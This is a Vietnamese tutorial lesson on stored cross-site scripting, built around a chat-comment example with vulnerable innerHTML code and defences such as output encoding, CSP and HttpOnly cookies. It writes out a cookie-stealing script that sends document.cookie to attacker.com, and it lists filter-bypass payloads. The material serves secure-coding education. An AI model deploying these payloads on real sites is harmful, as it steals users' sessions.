# Bài 36: Cross-Site Scripting (XSS)

> Lỗ hổng thứ hai trong phần **Common Vulnerabilities**, sau [SQL Injection (bài 35)](35-sql-injection.md). **XSS (Cross-Site Scripting)**: kẻ tấn công **chèn mã JavaScript** vào nội dung mà website **hiển thị cho người dùng khác**. Trình duyệt của nạn nhân sẽ **chạy đoạn script đó** như thể nó là của website.
>
> (Viết tắt là **XSS** thay vì CSS để tránh nhầm với Cascading Style Sheets.)

---

## 1. Kịch bản: website bình luận / chat

### 1.1. Hệ thống ban đầu

- Website **nhận bình luận** từ người dùng. Các user **chat với nhau**, lúc này có khoảng **1000 user**.
- Bình luận được **lưu vào database**, rồi **phát (broadcast)** tới mọi user qua một **feed**.
- Có **2 API**:
  - **submit**: gửi bình luận;
  - **fetch**: lấy các bình luận mới nhất.

```
  User ──submit comment──► Web App ──► DB: bảng USER_COMMENT
                                          ┌─────────────────────────┐
                                          │ COMMENT                 │
                                          ├─────────────────────────┤
                                          │ Hello everyone!         │
                                          │ Great product           │
                                          │ ...                     │
                                          └─────────────────────────┘
  1000 users ◄──fetch latest comments── Web App ◄── DB
```

**Code của trang web:** lấy các bình luận mới nhất từ DB và **hiển thị mỗi bình luận trong một đoạn `<p>`**:

```javascript
// ❌ Code dễ bị XSS: chèn nội dung bình luận như HTML
fetch("/api/comments/latest")
  .then(r => r.json())
  .then(comments => {
    comments.forEach(c => {
      container.innerHTML += "<p>" + c.comment + "</p>";
    });
  });
```

Đến đây **chưa thấy gì sai**: trang chỉ lấy bình luận trong DB và hiển thị cho mọi user.

### 1.2. Kẻ tấn công gửi bình luận chứa script

Kẻ tấn công dùng **chính API submit** để gửi bình luận. **Kèm theo** bình luận là **một đoạn script dưới dạng văn bản**. Chỉ gửi mỗi script cũng được, không quan trọng.

```html
Nice chat everyone!
<script>
  window.location = "http://attacker.com/?cookie=" + document.cookie;
</script>
```

### 1.3. Script được lưu vào DB, rồi phát tới mọi người

Ứng dụng được thiết kế để bình luận **đi vào DB trước**, lưu ở bảng **`USER_COMMENT`**, cột **`COMMENT`**:

```
  ┌───────────────────────────────────────────────────────────────┐
  │ COMMENT                                                       │
  ├───────────────────────────────────────────────────────────────┤
  │ Hello everyone!                                               │
  │ Great product                                                 │
  │ ...                                                           │
  │ Nice chat everyone! <script>window.location="http://attacker  │ ← bình luận thứ N
  │ .com/?cookie="+document.cookie</script>                       │   CHỨA SCRIPT
  └───────────────────────────────────────────────────────────────┘
```

Khi **bất kỳ user nào** lấy danh sách bình luận mới nhất:

```
  DB ──► Web App ──HTML response──► Browser của user 1 ──render──► CHẠY SCRIPT 💀
                                ──► Browser của user 2 ──render──► CHẠY SCRIPT 💀
                                ──► ...
                                ──► Browser của user 1000 ─────► CHẠY SCRIPT 💀
                                                                    │
                    GET http://attacker.com/?cookie=<cookie của từng nạn nhân>
                                                                    ▼
                                                            🕵️ attacker.com
```

1. User nhận về **HTML response**, gồm **văn bản** kẻ tấn công gửi **cùng với đoạn script**.
2. Có **1000 user** đang theo dõi bình luận, và **tất cả** đều nhận response này.
3. Trình duyệt **render** response. Vì trong đó **có script**, trình duyệt **thực thi luôn script**.

### 1.4. Script làm gì?

```javascript
window.location = "http://attacker.com/?cookie=" + document.cookie;
```

- Chuyển trình duyệt tới **`http://attacker.com`**, kèm tham số `cookie` (tên gì cũng được) có giá trị là **`document.cookie`**.
- `document.cookie` là JavaScript **lấy các cookie** mà JavaScript **được phép truy cập**.
- Kết quả: một request tới **attacker.com**, mang theo **cookie trong trình duyệt của user**.
- Nếu trình duyệt có **thông tin nhạy cảm** (vd: **token, session ID**), **tất cả** sẽ bị **gửi cho kẻ tấn công**.

---

## 2. Cách phòng chống theo bài giảng: **Validate đầu vào**

Có **nhiều cách** chống XSS. **Cách cơ bản nhất** là **kiểm tra đầu vào (validate input)**, thực hiện **ngay trong web application**:

| Mức xử lý | Cách làm |
|---|---|
| **Tốt nhất** | Phát hiện **ký tự XSS**, ví dụ **dấu ngoặc nhọn `<` `>`** hay bất kỳ ký tự nào **có thể dẫn tới thực thi script** (tức **không phải văn bản thuần**), thì **từ chối toàn bộ message** |
| **Ít nhất** | **Lọc bỏ** các ký tự đó, hoặc **biến đổi** chúng thành **ký tự vô hại** không thể thực thi như script |

```
  Đầu vào:  Nice chat! <script>alert(1)</script>
                │
                ▼  web application kiểm tra
   ┌────────────┴──────────────┬─────────────────────────────────────────┐
   ▼                           ▼                                         ▼
 TỪ CHỐI                    LỌC BỎ                                BIẾN ĐỔI (encode)
 400 Bad Request            "Nice chat! alert(1)"                 "Nice chat! &lt;script&gt;alert(1)&lt;/script&gt;"
                                                                  → trình duyệt HIỂN THỊ chữ, không chạy
```

---

> **📝 Bổ sung, ngoài bài giảng: Output encoding mới là tuyến phòng thủ CHÍNH**
>
> Validate đầu vào **có ích** nhưng **không đủ**, và **lọc theo danh sách ký tự cấm (blacklist)** rất dễ bị vượt qua:
> - XSS **không cần `<script>`**:
>   - `<img src=x onerror="...">`
>   - `<a href="javascript:...">`
>   - `<svg onload=...>`
>   - chèn vào **thuộc tính HTML** hay **chuỗi JavaScript** thì thậm chí **không cần dấu `<`**.
>   - Chi tiết kỹ thuật: theo chuẩn HTML5, thẻ `<script>` chèn qua **`innerHTML`** sẽ **không chạy**, nhưng `<img src=x onerror=...>` thì **chạy**. Nếu **server render HTML trực tiếp** (như bài giảng mô tả: "response là HTML") thì `<script>` **chạy bình thường**. Kẻ tấn công sẽ chọn payload phù hợp, nên phải chặn **mọi** dạng.
> - Dữ liệu có thể vào DB từ **nhiều đường** (import, API khác, dữ liệu cũ), không qua bộ lọc.
> - Có khi **cần** cho nhập `<`, ví dụ bình luận "giá < 100k" hay đoạn code.
>
> **Nguyên tắc OWASP:** **encode đầu ra theo đúng ngữ cảnh** (context-aware output encoding) **tại thời điểm hiển thị**:
>
> | Ngữ cảnh hiển thị | Encode | Ví dụ công cụ |
> |---|---|---|
> | Nội dung HTML `<p>…</p>` | HTML entity: `<` → `&lt;`, `>` → `&gt;`, `&` → `&amp;`, `"` → `&quot;`, `'` → `&#x27;` | Thymeleaf `th:text`, JSP `<c:out>`, OWASP Java Encoder `Encode.forHtml()` |
> | Thuộc tính HTML | Encode thuộc tính, **luôn đặt trong dấu nháy** | `Encode.forHtmlAttribute()` |
> | Trong JavaScript | JavaScript string escape | `Encode.forJavaScript()` |
> | URL | URL encode + **chỉ cho `http/https`** (chặn `javascript:`) | `Encode.forUriComponent()` |
>
> **Phía trình duyệt:** dùng **`textContent`** thay cho `innerHTML`:
> ```javascript
> // ✅ An toàn: nội dung luôn được coi là VĂN BẢN
> const p = document.createElement("p");
> p.textContent = c.comment;
> container.appendChild(p);
> ```
> Các framework hiện đại **tự escape** mặc định: React `{comment}`, Angular `{{comment}}`, Vue `{{ }}`. Lỗ hổng chỉ xuất hiện khi **chủ động tắt** escape, như `dangerouslySetInnerHTML`, `[innerHTML]`, `v-html`.
>
> Nếu **buộc phải cho phép HTML** (trình soạn thảo rich text), dùng **thư viện sanitize theo allowlist**: **DOMPurify** (JS), **OWASP Java HTML Sanitizer**. **Không** tự viết regex.

> **📝 Bổ sung, ngoài bài giảng: các lớp phòng thủ khác**
> - **Cookie `HttpOnly`** ([bài 32](32-client-side-token-storage.md)): `document.cookie` **không đọc được** cookie này, nên **chính cuộc tấn công trong bài sẽ thất bại** nếu session/token nằm trong cookie HttpOnly. Đây là lý do bài 32 khuyên **không lưu token trong local storage**. Lưu ý: HttpOnly **không ngăn** script **gửi request thay user**.
> - **Content Security Policy (CSP)**: header bảo trình duyệt **chỉ chạy script từ nguồn cho phép**:
>   ```http
>   Content-Security-Policy: default-src 'self'; script-src 'self' 'nonce-r4nd0m'; object-src 'none'; base-uri 'none'
>   ```
>   → Script **inline** do kẻ tấn công chèn **không có nonce** nên **bị chặn**. Gửi dữ liệu tới `attacker.com` cũng bị hạn chế bởi `connect-src`/`img-src`.
> - **Trusted Types** (Chrome/Edge): buộc mọi chỗ gán `innerHTML` phải đi qua hàm sanitize.
> - Trả JSON với `Content-Type: application/json` đúng chuẩn, thêm `X-Content-Type-Options: nosniff`.

> **📝 Bổ sung, ngoài bài giảng: 3 loại XSS**
>
> | Loại | Script nằm ở đâu | Ví dụ |
> |---|---|---|
> | **Stored (lưu trữ)** | **Lưu trong DB** rồi phát cho **nhiều nạn nhân** | **Chính ví dụ trong bài**: bình luận chứa script → 1000 user bị ảnh hưởng. **Nguy hiểm nhất** |
> | **Reflected (phản xạ)** | Trong **URL/request**, server **phản chiếu** lại ngay trong response | `https://shop.com/search?q=<script>…</script>`, nạn nhân bị lừa bấm link |
> | **DOM-based** | Chỉ xảy ra **phía trình duyệt**: JS đọc `location.hash`, `postMessage`… rồi ghi vào `innerHTML` | `https://shop.com/#<img src=x onerror=…>` |
>
> **Hậu quả của XSS** không chỉ là đánh cắp cookie, mà còn: **thực hiện thao tác thay user** (đổi email, chuyển tiền), **ghi lại phím gõ**, **giả mạo form đăng nhập** ngay trên trang thật, **phát tán** như sâu (worm) qua bình luận…

---

## 💡 Ý chính

> - **XSS:** kẻ tấn công gửi nội dung **chứa script**. Website **lưu vào DB** rồi **hiển thị cho user khác**, và trình duyệt của họ **thực thi script** khi render.
> - **Ví dụ:**
>   - Bình luận chứa `<script>window.location="http://attacker.com/?cookie="+document.cookie</script>` được lưu vào bảng `USER_COMMENT`.
>   - **1000 user** fetch bình luận thì trình duyệt **chạy script**, và **cookie (thông tin nhạy cảm)** của từng người bị **gửi tới attacker.com**.
> - **Phòng chống (bài giảng):** **validate đầu vào** ngay tại web application.
>   - Phát hiện ký tự có thể chạy script (`<`, `>`…) thì **từ chối cả message**.
>   - Ít nhất cũng **lọc bỏ** hoặc **biến đổi** chúng thành ký tự **vô hại**.
> - **Bổ sung:**
>   - **Output encoding theo ngữ cảnh**, `textContent`, và framework tự escape là tuyến **chính**.
>   - Thêm **cookie HttpOnly**, **CSP**, và **sanitizer** (DOMPurify) khi cần cho phép HTML.

---

### Ghi chú sửa lỗi transcript

| Transcript | Sửa thành | Ghi chú |
|---|---|---|
| "the broadcast actually happens through a **fed statement**" | through a **feed** (of comments) | Nghe nhầm. Ý là luồng/feed bình luận |
| "they can submit a **statement** and they can fetch a **statement**" | they can submit a **comment** and fetch **comments** | Dùng từ chưa chính xác. Hai API là submit và fetch bình luận |
| "all the callers of the latest message directly **gets** this" | directly **get** this | Sai ngữ pháp |
| "**And in under it** there are several rows" | **Under it** there are several rows | Thừa từ |
| "**Let's, let's** say these are the two APIs" | Let's say… | Lặp từ |
| "the **all** the subscribers to the, all the callers" | all the subscribers, i.e. all the callers | Nói vấp |
| "**http attacker.com**" | `http://attacker.com` | Chuẩn hóa URL |
| "**document dot cookie**" | `document.cookie` | Chuẩn hóa mã |
| "go to this location" | `window.location = ...` | Chuẩn hóa mã (dựng lại theo mô tả) |
